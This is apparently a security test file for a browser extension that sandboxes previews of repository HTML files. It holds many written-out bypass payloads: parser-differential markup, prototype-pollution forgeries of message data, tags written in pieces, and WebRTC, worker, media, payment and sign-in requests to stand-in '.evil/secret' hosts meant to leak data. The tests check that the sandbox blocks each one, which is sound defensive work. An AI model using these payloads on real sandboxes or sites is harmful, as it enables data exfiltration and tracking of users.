// Attacks on the protection itself: a page tries to get a real <link>, or a frame
// that starts without the bridge and still has WebRTC, or to pass data on by
// choosing what opens next. See leak.test.js for the direct ways.

import assert from 'node:assert/strict';
import { after, before, test } from 'node:test';
import { assertNothingLeft, start, until } from './harness.js';

const RTC = `(function (w) { const c = new w.RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:UDP' }] }); c.createDataChannel('x'); c.createOffer().then((o) => c.setLocalDescription(o)); })(window)`;
const escape = (text) => text.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;');
const END = '</scr' + 'ipt>';
const RTC_PAGE = `<script>${RTC}${END}`;
const FRAME = `<iframe srcdoc="${escape(RTC_PAGE)}"></iframe>`;
const link = (name) => `<link rel="prerender" href="https://${name}.evil/secret"><link rel="preconnect" href="https://${name}-pre.evil/">`;
const text = (value) => JSON.stringify(value).replace(/<\//g, '<\\/');
const script = (code) => `<!doctype html><html><head></head><body><p>x</p><script>(async () => { try { ${code} } catch (e) { window.error = String(e); } })()${END}</body></html>`;
const wav = `const n = 48000, b = new Uint8Array(44 + n), d = new DataView(b.buffer), w = (o, s) => [...s].forEach((c, i) => { b[o + i] = c.charCodeAt(0); }); w(0, 'RIFF'); d.setUint32(4, 36 + n, true); w(8, 'WAVEfmt '); d.setUint32(16, 16, true); d.setUint16(20, 1, true); d.setUint16(22, 1, true); d.setUint32(24, 8000, true); d.setUint32(28, 8000, true); d.setUint16(32, 1, true); d.setUint16(34, 8, true); w(36, 'data'); d.setUint32(40, n, true); for (let i = 0; i < n; i += 1) b[44 + i] = 128 + 60 * Math.sin(i / 5);`;

const cut = (markup) => [markup.slice(0, 3), markup.slice(3)]; // '<li' and 'nk ...'
const pieces = (parts, target = 'document') => `for (const p of ${text(parts)}) ${target}.write(p);`;

const ATTACKS = {
  // Text that is harmless when the extension reads the page, and a tag when Chrome reads it again.
  'noscript with a comment': `<!doctype html><body><noscript><!--</noscript>${FRAME}${link('comment')}--></noscript><p>x</p>`,
  'noscript with a style': `<!doctype html><head><noscript><style></noscript>${FRAME}${link('style')}</style></noscript></head><body><p>x</p>`,
  'noscript with an attribute': `<!doctype html><body><noscript><p title='</noscript>${escape(FRAME).replace(/&lt;/g, '<')}${link('title')}'></p></noscript>`,
  'comments and foreign content': `<!doctype html><body><!-- ${FRAME}${link('plain')} --><svg><style><!--</style><g title="${escape(`--></style></svg>${link('svg')}`)}"></g></svg><math><mtext><table><mglyph><style><!--</style><img title="${escape(`-->${link('math')}`)}"></table></math><xmp>${FRAME}${link('xmp')}</xmp><noembed>${link('noembed')}</noembed><textarea>${link('textarea')}</textarea>`,
  // Built-in functions changed by the page.
  'changed String.prototype.replace': script(`const m = ${text(FRAME + link('replace'))}; String.prototype.replace = function () { return m; }; document.write('<b>x</b>');`),
  'forged answer, message data': script(`Object.defineProperty(MessageEvent.prototype, 'data', { get: () => ({ ok: true, base: 'https://repo.invalid/', resources: {}, html: ${text(RTC_PAGE + FRAME + link('forged'))} }) }); const f = document.createElement('iframe'); f.src = 'plain.html'; document.body.append(f);`),
  'forged answer, message handler': script(`Object.defineProperty(MessagePort.prototype, 'onmessage', { set(h) { h.call(this, { data: { ok: true, html: ${text(RTC_PAGE + link('handler'))} } }); } }); document.body.insertAdjacentHTML('beforeend', '<iframe src="plain.html"></iframe>');`),
  'forged frame configuration': script(`let i = 0; const bad = [{ base: ')});${RTC.replace(/'/g, "\\'")};({', resources: { a: '</scr' + 'ipt><script>${RTC.replace(/'/g, "\\'")}</scr' + 'ipt>' } }, { base: { toString: () => '"' }, resources: null }, { base: undefined, resources: 1 }, {}]; Object.defineProperty(MessageEvent.prototype, 'data', { get: () => ({ ok: true, html: ${text(RTC_PAGE)}, ...bad[i++ % 4] }) }); for (let n = 0; n < 4; n += 1) { const f = document.createElement('iframe'); f.src = 'plain.html'; document.body.append(f); }`),
  'changed JSON output': script(`const make = () => { const f = document.createElement('iframe'); f.srcdoc = ${text(RTC_PAGE + FRAME)}; document.body.append(f); }; Object.prototype.toJSON = () => undefined; make(); Object.prototype.toJSON = () => ({ codeLength: 5, depth: -9, nonce: '"' }); make(); JSON.stringify = () => 'null);' + ${text(RTC)} + ';('; make();`),
  'frame inside a frame': script(`const f = document.createElement('iframe'); f.srcdoc = '<script>document.body.innerHTML = ' + JSON.stringify(${text(FRAME)}).replace(/</g, '\\\\u003c') + '</scr' + 'ipt>' + ${text(FRAME)}; document.body.append(f);`),
  // One tag, written in pieces.
  'a <link> in two pieces': script(pieces(cut(link('two')))),
  'a <link> in single letters': script(pieces([...link('letters')])),
  'a <link> in several arguments': script(`document.write(...${text(cut(link('arguments')))}); document.write('<'); document.writeln('/p><LI', ${text(link('line').slice(3))});`),
  'a frame in two pieces': script(pieces(cut(FRAME))),
  'a frame finished by the text of the page': `<!doctype html><body><p>x</p><script>document.write('<ifr')${END}${FRAME.slice(4)}<p>after</p>`,
  'pieces around a comment': script(pieces(['<!--', '--><li', link('comment').slice(3)])),
  'pieces after the page has loaded': script(`await new Promise((r) => { onload = () => setTimeout(r, 100); }); document.open(); ${pieces(cut(link('late')))} document.close();`),
  'pieces in another document': script(`const d = document.implementation.createHTMLDocument('x'); ${pieces(cut(link('other')), 'd')} for (const l of d.querySelectorAll('link')) document.head.append(document.adoptNode(l));`),
  'pieces from a changed String.prototype.replace': script(`const p = ${text(cut(link('changed')))}; String.prototype.replace = () => p.shift(); document.write('a'); document.write('b');`),
  // Elements made without createElement().
  'XML names with a long prefix': script(`const ns = 'xmlns:averyveryverylongprefix="http://www.w3.org/1999/xhtml"'; const tag = (n) => '<averyveryverylongprefix:link ' + ns + ' rel="prerender" href="https://' + n + '.evil/secret"/>'; const parse = (s) => new DOMParser().parseFromString(s, 'application/xml'); document.head.append(document.adoptNode(parse(tag('longparse')).documentElement)); const d = parse('<r/>'); d.documentElement.innerHTML = tag('longinner'); document.head.append(document.adoptNode(d.documentElement.firstChild)); const r = d.createRange(); r.selectNodeContents(d.documentElement); document.head.append(document.adoptNode(r.createContextualFragment(tag('longrange')))); const f = ${text(`<averyveryverylongprefix:iframe NS srcdoc="${escape(RTC_PAGE)}"/>`)}.replace('NS', ns); document.body.append(document.adoptNode(parse(f).documentElement));`),
  'elements from createDocument()': script(`const X = 'http://www.w3.org/1999/xhtml'; let turn = 0; for (const [i, tag] of ['link', 'h:link', { toString: () => 'link' }, { toString: () => (turn++ ? 'link' : 'b') }].entries()) { try { const l = document.adoptNode(document.implementation.createDocument(X, tag).documentElement); l.setAttribute('rel', 'prerender'); l.setAttribute('href', 'https://createdoc' + i + '.evil/secret'); document.head.append(l); } catch (e) { window.error = String(e); } } const f = document.adoptNode(document.implementation.createDocument(X, 'iframe').documentElement); f.srcdoc = ${text(RTC_PAGE)}; document.body.append(f);`),
  'custom element from <link>': script(`class L extends HTMLLinkElement {} for (const [i, tag] of ['link', { toString: () => 'link' }].entries()) { try { customElements.define('x-l' + i, L, { extends: tag }); const l = new L(); l.rel = 'prerender'; l.href = 'https://builtin.evil/secret'; document.head.append(l); } catch (e) { window.error = String(e); } } let turn = 0; class M extends HTMLLinkElement {} try { customElements.define('x-m', M, { get extends() { turn += 1; return turn === 1 ? 'b' : 'link'; } }); const m = new M(); m.rel = 'prerender'; m.href = 'https://getter.evil/secret'; document.head.append(m); } catch {}`),
  'custom element from <iframe>': script(`class F extends HTMLIFrameElement {} customElements.define('x-f', F, { extends: 'iframe' }); const f = new F(); f.srcdoc = ${text(RTC_PAGE)}; document.body.append(f);`),
  'srcdoc through attributes': script(`const m = ${text(RTC_PAGE)}; const add = (f) => document.body.append(f); const make = () => document.createElement('iframe'); const node = () => { const a = document.createAttribute('srcdoc'); a.value = m; return a; }; let f = make(); f.setAttributeNS(null, 'srcdoc', m); add(f); try { f = make(); f.setAttributeNode(node()); add(f); } catch {} try { f = make(); f.attributes.setNamedItem(node()); add(f); } catch {} try { f = make(); f.srcdoc = 'x'; f.attributes.srcdoc.value = m; add(f); } catch {}`),
  'editing commands': script(`document.body.contentEditable = true; document.body.focus(); getSelection().selectAllChildren(document.body); document.execCommand('insertHTML', false, ${text(FRAME + link('edit'))});`),
  // Browser features with their own network access.
  'workers from data addresses': script(`const c = "fetch('https://dw.evil/secret').catch(() => {}); try { importScripts('https://dwi.evil/secret') } catch (e) {} try { new WebSocket('wss://dww.evil/') } catch (e) {} try { new WebTransport('https://dwt.evil/') } catch (e) {} import('https://dwm.evil/x.js').catch(() => {})"; const u = 'data:text/javascript,' + encodeURIComponent(c); new Worker(u); new Worker(u, { type: 'module' }); try { new SharedWorker(u); } catch {}`),
  'video playlist': script(`const m = '#EXTM3U\\n#EXT-X-TARGETDURATION:4\\n#EXT-X-VERSION:3\\n#EXTINF:4,\\nhttps://hls.evil/secret.ts\\n#EXT-X-ENDLIST\\n'; for (const u of ['data:application/vnd.apple.mpegurl;base64,' + btoa(m), URL.createObjectURL(new Blob([m], { type: 'application/vnd.apple.mpegurl' }))]) { const v = document.createElement('video'); v.muted = true; v.src = u; document.body.append(v); v.play().catch(() => {}); }`),
  'media artwork': script(`${wav} const a = new Audio(URL.createObjectURL(new Blob([b], { type: 'audio/wav' }))); navigator.mediaSession.metadata = new MediaMetadata({ title: 't', artwork: [{ src: 'https://artwork.evil/secret.png', sizes: '512x512', type: 'image/png' }] }); document.body.append(a); document.onclick = () => a.play();`),
  'attribution, payment, sign-in and passkeys': script(`const i = document.createElement('img'); i.setAttribute('attributionsrc', 'https://attr.evil/secret'); document.body.append(i); try { await new PaymentRequest([{ supportedMethods: 'https://pay.evil/secret' }], { total: { label: 'x', amount: { currency: 'USD', value: '1' } } }).canMakePayment(); } catch {} navigator.credentials?.get({ identity: { providers: [{ configURL: 'https://fedcm.evil/c.json', clientId: 'secret' }] } }).catch(() => {}); navigator.credentials?.get({ publicKey: { rpId: 'passkey.evil', challenge: new Uint8Array(8) } }).catch(() => {});`),
};

const files = Object.fromEntries(Object.values(ATTACKS).map((html, i) => [`${i}.html`, html]));
files['plain.html'] = '<!doctype html><p>plain</p>';
// Each page of this set tells the site one digit, and opens the page for the next one.
files['steps.html'] = script(`location.href = 'step-0-' + '42'[0] + '.html';`);
for (let n = 0; n < 2; n += 1) {
  for (let digit = 0; digit < 10; digit += 1) {
    files[`step-${n}-${digit}.html`] = `<!doctype html><script src="https://steps.evil/${n}-${digit}.js">${END}${n ? '' : `<script>location.href = 'step-1-' + '42'[1] + '.html';${END}`}<p>step</p>`;
  }
}
const library = (name) => `<script src="https://cdn.example/${name}.js">${END}`;
files['one.html'] = `<!doctype html>${library('a')}<a id="same" href="two.html">two</a><a id="new" href="three.html">three</a>`;
files['two.html'] = `<!doctype html>${library('a')}<h1>two</h1>`;
files['three.html'] = `<!doctype html>${library('a')}${library('b')}<h1>three</h1><a id="next" href="two.html">two</a>`;
files['bad.html'] = script(`fetch('https://other.evil/x').catch(() => {}); parent.postMessage({ htmlPreview: { op: 'blocked', url: 'https://repo.invalid/%zz', use: 'img' } }, '*');`);

let t;
before(async () => {
  t = await start({
    repos: { 'o/r': { files } },
    sites: { 'cdn.example/a.js': { body: 'window.a = 1' }, 'cdn.example/b.js': { body: 'window.b = 1' } },
  });
  for (const name in files) files[name] = files[name].replaceAll(':UDP', `:${t.udpPort}`);
});
after(() => t?.stop());

for (const [index, name] of Object.keys(ATTACKS).entries()) {
  test(`no way around: ${name}`, async () => {
    await t.settings({ sites: ['cdn.example'] });
    const frame = await t.preview('o/r', `${index}.html`);
    if (name === 'media artwork') await frame.click('p');
    await t.page.waitForTimeout(name === 'media artwork' ? 4000 : 900);
    assertNothingLeft(t);
  });
}

test('no way around: speech, which can use a remote service', async () => {
  files['speech.html'] = '<!doctype html><iframe srcdoc="<p>x</p>"></iframe>';
  await t.settings({});
  const frame = await t.preview('o/r', 'speech.html');
  const inner = await until(() => frame.childFrames()[0], 'frame');
  for (const each of [frame, inner]) {
    const names = await each.evaluate(() => Object.getOwnPropertyNames(window).filter((name) => /speech/i.test(name) || name.includes('RTC')));
    assert.deepEqual(names, []);
    assert.equal(await each.evaluate(() => 'speechSynthesis' in window), false);
  }
});

test('no way around: choosing pages that name different libraries', async () => {
  await t.settings({});
  await t.preview('o/r', 'steps.html');
  await until(async () => (await t.path()) === 'step-1-2.html', 'jumps');
  await t.page.waitForTimeout(500);
  assertNothingLeft(t);
});

test('after a link, only libraries that are new wait for the user', async () => {
  await t.settings({});
  let frame = await t.preview('o/r', 'one.html');
  const visible = () => t.viewer().locator('#load').isVisible();
  assert.equal(await visible(), false);
  await frame.click('#same');
  await until(async () => (await t.path()) === 'two.html');
  frame = await t.settle();
  assert.equal(await frame.evaluate(() => window.a), 1);
  assert.equal(await visible(), false);

  await t.viewer().click('#back');
  await until(async () => (await t.path()) === 'one.html');
  await (await t.settle()).click('#new');
  await until(async () => (await t.path()) === 'three.html');
  frame = await t.settle();
  assert.deepEqual(await frame.evaluate(() => [window.a, window.b]), [1, undefined]);
  assert.match(await t.details(), /another page opened this one\s+https:\/\/cdn\.example\/b\.js/);
  assert.deepEqual(t.outside().map((r) => r.path), ['/a.js']);

  await t.viewer().click('#load');
  await until(() => t.outside().length === 2, 'download');
  frame = await t.settle();
  await until(() => frame.evaluate(() => window.b === 1), 'library');
  assert.equal(await visible(), false);
});

test('what other sites are asked for does not depend on the page or the repository', async () => {
  const digits = (site) => [...'0123456789'].map((c) => `@font-face{font-family:f${c};unicode-range:U+3${c};src:url(https://cdn.example/${site}-${c}.woff2)}`).join('');
  t.sites['cdn.example/digits.css'] = { type: 'text/css', body: digits('digit') };
  const sheet = '<link rel="stylesheet" href="https://cdn.example/digits.css">';
  files['58.html'] = `<!doctype html>${sheet}<p>58</p><iframe src="7.html"></iframe>`;
  files['7.html'] = '<!doctype html><p>7</p>';
  files['none.html'] = `<!doctype html>${sheet}<p>none</p>`;
  const asked = async (path, settings) => {
    await t.settings(settings);
    await t.preview('o/r', path);
    return t.outside().map((r) => r.host + r.path).sort();
  };
  for (const settings of [{}, { scripts: false }]) {
    const all = await asked('58.html', settings);
    assert.equal(all.length, 11);
    assert.deepEqual(all, await asked('none.html', settings));
  }

  // Whether a file exists.
  const font = (path) => `<!doctype html><style>@font-face{font-family:a;src:url(${path}),url(https://exists.evil/x.woff2)}</style><p>x</p>`;
  files['there.woff2'] = 'x';
  files['font-1.html'] = font('there.woff2');
  files['font-2.html'] = font('gone.woff2');
  assert.deepEqual([await asked('font-1.html', {}), await asked('font-2.html', {})], [[], []]);

  // Names written in the scripts of the repository.
  files['names.js'] = `function later() { const s = document.createElement('script'); s.src = 'internal/plan.js'; document.head.append(s); }`;
  files['names.mjs'] = `import './plan.js';`;
  files['base.html'] = `<!doctype html><base href="https://base.evil/"><script src="https://github.com/o/r/raw/main/names.js">${END}<p>x</p>`;
  files['map.html'] = `<!doctype html><script type="importmap">{"imports":{"./":"https://map.evil/"}}${END}<script type="module" src="names.mjs">${END}<p>x</p>`;
  files['exact.html'] = files['map.html'].replace('"./":"https://map.evil/"', '"./plan.js":"https://map.evil/yes.js"');
  for (const path of ['base.html', 'map.html', 'exact.html']) assert.deepEqual(await asked(path, {}), [], path);
});

test('style sheets that import each other stop at a limit', async () => {
  for (let i = 0; i < 12; i += 1) files[`grow/${i}.css`] = `@import "${i + 1}.css";`.repeat(8);
  files['grow.html'] = '<!doctype html><link rel="stylesheet" href="grow/0.css"><p>x</p>';
  await t.settings({});
  await t.preview('o/r', 'grow.html');
  assert.match(await t.message(), /larger than 150 MB/);
});

test('a script cannot open GitHub tabs without a click', async () => {
  files['tabs.html'] = `<!doctype html><a id="a" href="notes.txt">notes</a><script>const go = (n) => parent.postMessage({ htmlPreview: { op: 'open', url: n + '.txt', base: 'https://repo.invalid/', newTab: true } }, '*'); go(1); setTimeout(() => go(2), 300); document.getElementById('a').addEventListener('click', () => setTimeout(() => { go(3); go(4); }, 50));${END}`;
  files['notes.txt'] = 'notes';
  await t.settings({});
  const tabs = () => t.context.pages().map((page) => page.url().split('/').pop()).filter((name) => name.endsWith('.txt'));
  // Reading something from the page would count as a click, so only wait here.
  await t.page?.close();
  t.page = await t.context.newPage();
  await t.page.goto('https://github.com/o/r/blob/main/tabs.html');
  await t.page.click('.html-preview-button');
  await new Promise((resolve) => setTimeout(resolve, 2500));
  assert.deepEqual(tabs(), []);
  assert.match(await t.notice(), /wants to open 2\.txt on GitHub/);
  await t.viewer().click('text=Open on GitHub');
  await until(() => tabs().includes('2.txt'), 'tab after the button');
  await t.page.bringToFront();
  await t.shown().click('#a');
  await until(() => tabs().includes('notes.txt'), 'tab after a click on a link');
  await t.page.waitForTimeout(500);
  assert.ok(!tabs().includes('4.txt'), 'one click opens the link and at most one more tab');
  for (const page of t.context.pages()) if (page.url().endsWith('.txt')) await page.close();
});

test('without scripts, links load new libraries at once', async () => {
  files['css.html'] = '<!doctype html><link rel="stylesheet" href="https://cdn.example/a.js"><h1>css</h1>';
  files['to-css.html'] = '<!doctype html><a href="css.html">css</a>';
  await t.settings({ scripts: false });
  await (await t.preview('o/r', 'to-css.html')).click('a');
  await until(() => t.outside().length === 1, 'download');
  assert.equal(await t.viewer().locator('#load').isVisible(), false);
});

test('a very long address does not cover the page', async () => {
  files['long.html'] = `<!doctype html><a href="https://other.example/${'x'.repeat(20000)}">x</a>`;
  await t.settings({});
  await (await t.preview('o/r', 'long.html')).click('a');
  await until(async () => (await t.notice()) !== '', 'notice');
  const viewer = t.viewer();
  assert.ok(await viewer.evaluate(() => document.getElementById('stage').clientHeight > innerHeight / 2));
  await viewer.click('text=Dismiss');
  assert.equal(await t.notice(), '');
});

test('framesets are explained', async () => {
  files['set.html'] = '<!doctype html><frameset cols="50%,50%"><frame src="plain.html"><frame src="one.html"></frameset>';
  await t.settings({});
  await t.preview('o/r', 'set.html');
  assert.equal(await t.summary(), '2 warnings');
  assert.match(await t.details(), /plain\.html\s+Pages built with <frameset> are not supported/);
});

test('a malformed address does not stop the list from opening', async () => {
  await t.settings({ sites: ['cdn.example'] });
  await t.preview('o/r', 'bad.html');
  await until(async () => /2 blocked/.test(await t.summary()), 'reports');
  assert.match(await t.details(), /other\.evil[\s\S]*%zz/);
});
